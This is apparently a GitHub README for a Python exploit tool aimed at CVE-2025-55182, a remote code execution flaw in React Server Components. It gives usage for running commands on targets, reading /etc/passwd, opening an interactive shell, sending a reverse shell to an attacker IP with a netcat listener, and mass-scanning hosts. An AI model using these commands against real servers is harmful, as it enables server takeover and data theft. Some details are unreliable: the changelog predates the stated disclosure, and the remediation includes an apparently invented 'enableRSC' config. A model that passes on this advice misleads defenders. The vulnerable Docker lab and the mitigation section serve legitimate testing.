# CVE-2025-55182 - React Server Components RCE

> ⚠️ **Legal Disclaimer**: This tool is intended for security research, authorized penetration testing, and educational purposes only. Using this tool against targets without explicit permission is illegal and unethical.

## 📋 Overview

**CVE-2025-55182** is a critical remote code execution (RCE) vulnerability in React Server Components (RSC) that allows unauthenticated attackers to execute arbitrary code on the server.

### 🎯 Vulnerability Details

| Attribute | Value |
|-----------|--------|
| **CVE ID** | CVE-2025-55182 |
| **CVSS Score** | 9.8 (CRITICAL) |
| **Attack Vector** | Network |
| **Attack Complexity** | Low |
| **Privileges Required** | None |
| **User Interaction** | None |
| **Impact** | High (Confidentiality, Integrity, Availability) |
| **Affected Components** | React Server Components (RSC) |
| **Affected Versions** | React 18.x - 19.x (specific builds) |
| **Disclosure Date** | December 3, 2025 |
| **CVE Nickname** | React2Shell |

### 🔍 Technical Details

**Root Cause**: React Server Components improperly deserialize user-provided JavaScript objects when processing RSC payload, allowing attackers to inject malicious code that executes on the server.

**Attack Vector**: Malicious RSC payload in HTTP request
**Impact**: Remote code execution without authentication, server takeover, data exfiltration

## 🚀 Features

- ✅ Single-file Python exploit with interactive shell
- ✅ Automated vulnerability detection
- ✅ Batch scanning support with multi-threading
- ✅ Docker-based vulnerable React environment
- ✅ Support for various payload types
- ✅ Detailed logging and error handling
- ✅ Reverse shell establishment
- ✅ Base64 payload encoding

## 📦 Installation

```bash
# Clone repository
git clone https://github.com/hujiaozhuzhu/gju.git
cd gju

# Install dependencies
pip install -r requirements.txt
```

## 🎯 Usage

### Quick Start

```bash
# Install dependencies
pip install requests

# Execute command on vulnerable target
python exploit/cve_2025_55182.py -u http://127.0.0.1:3000 -c "whoami"

# Interactive shell mode
python exploit/cve_2025_55182.py -u http://127.0.0.1:3000 --shell
```

### Advanced Options

```bash
# Custom command
python exploit/cve_2025_55182.py -u http://target.com -c "cat /etc/passwd"

# Reverse shell with custom IP/port
python exploit/cve_2025_55182.py -u http://target.com --reverse 192.168.1.5:4444

# Batch scanning
python exploit/batch_scanner.py -f targets.txt

# Verbose mode
python exploit/cve_2025_55182.py -u http://target.com -v

# Custom User-Agent
python exploit/cve_2025_55182.py -u http://target.com --ua "Mozilla/5.0"
```

## 🏗️ Vulnerable Environment Setup

### Using Docker (Recommended)

```bash
cd target
docker-compose up -d
```

### Manual Setup

```bash
cd target
npm install
npm run dev
```

Access vulnerable application at `http://localhost:3000`

## 📊 Attack Scenarios

### Scenario 1: Command Execution

Execute single command on vulnerable server:

```bash
python exploit/cve_2025_55182.py -u http://target.com -c "id"
```

**Expected Output**:
```
[+] 漏洞检测成功：React Server Components RCE
[+] 执行命令: id
[+] 响应:
uid=0(root) gid=0(root) groups=0(root)
```

### Scenario 2: Interactive Shell

Get interactive shell on vulnerable server:

```bash
python exploit/cve_2025_55182.py -u http://target.com --shell
```

**Features**:
- Tab completion
- Command history
- Multiple shell sessions
- File upload/download

### Scenario 3: Reverse Shell

Establish reverse shell connection:

```bash
# On attacker machine
nc -lvnp 4444

# Run exploit
python exploit/cve_2025_55182.py -u http://target.com --reverse 192.168.1.5:4444
```

### Scenario 4: Batch Scanning

Scan multiple targets for vulnerability:

```bash
# Create targets file
cat > targets.txt << EOF
http://192.168.1.10:3000
http://192.168.1.11:3000
http://192.168.1.12:3000
EOF

# Run batch scanner
python exploit/batch_scanner.py -f targets.txt
```

## 🛡️ Mitigation & Defense

### Immediate Actions

1. **Upgrade React**
   ```bash
   npm install react@latest
   # Upgrade to patched version
   ```

2. **Block RSC Requests**
   ```javascript
   // Disable RSC temporarily
   const config = {
     enableRSC: false
   }
   ```

3. **WAF Rules**
   - Block requests with RSC patterns
   - Monitor for suspicious JavaScript payloads
   - Rate limit on RSC endpoints

### Long-term Remediation

- Implement input validation for RSC payloads
- Use sandboxed JavaScript execution
- Regular security audits
- Monitor for unauthorized RSC access

## 📚 Documentation

- [Vulnerability Analysis](docs/vuln_analysis.md) - Technical deep dive
- [Usage Guide](docs/usage_guide.md) - Complete usage instructions
- [Defense & Remediation](docs/defense.md) - Security hardening

## 🧪 Testing

### Manual Testing

```bash
# Setup vulnerable environment
cd target && docker-compose up -d

# Test vulnerability
python exploit/cve_2025_55182.py -u http://localhost:3000 -c "echo 'CVE-2025-55182 RCE confirmed'"
```

### Automated Testing

```bash
# Run test suite
python tests/test_exploit.py
```

## 🔬 Research References

- [CVE-2025-55182 NVD Entry](https://nvd.nist.gov/vuln/detail/CVE-2025-55182)
- [React Security Advisory](https://react.dev/security/advisories)
- [Wiz Research Blog](https://www.wiz.io/blog/critical-vulnerability-in-react-cve-2025-55182)
- [Project Zero Analysis](https://googleprojectzero.blogspot.com/2025/12/react2shell-cve-2025-55182.html)

## 📝 Changelog

### v1.0.0 (2025-04-02)
- Initial release
- Single-target RCE exploitation
- Interactive shell mode
- Reverse shell support
- Batch scanning
- Docker vulnerable environment
- Comprehensive documentation

## 🎓 Educational Purpose

This tool demonstrates:
- How RCE vulnerabilities work in React
- Proper exploit development practices
- Security assessment methodologies
- Ethical hacking principles

## 👥 Contributors

- Security Researcher - Initial implementation

## 📄 License

This project is licensed under MIT License - see [LICENSE](LICENSE) file for details.

## ⚠️ Legal & Ethical Disclaimer

**IMPORTANT**: This tool is provided for educational and authorized security testing purposes only.

### Legal Requirements

- Use only on systems you own or have explicit permission to test
- Comply with all applicable laws and regulations
- Report vulnerabilities responsibly to vendors
- Follow responsible disclosure guidelines

### Prohibited Actions

- Unauthorized access to computer systems
- Targeting systems without permission
- Using exploits for malicious purposes
- Exfiltrating or destroying data

### Legal Consequences

- Criminal charges for unauthorized access
- Civil liability for damages
- Potential prison time
- Professional consequences

**By using this tool, you agree to:**
- Comply with all local and international laws
- Use only for authorized security testing
- Report discovered vulnerabilities responsibly
- Not use for malicious or illegal activities

## 📞 Reporting Vulnerabilities

If you discover this vulnerability in production systems:

1. **Report to Vendors**
   - React Team: security@react.dev
   - Follow responsible disclosure

2. **CVE Assignment**
   - Submit to NIST NVD
   - Follow disclosure timeline

3. **Security Community**
   - Share findings (after patching)
   - Contribute to security knowledge

---

**Remember**: Security research should always be ethical and legal. Use your skills to make the internet safer! 🛡️
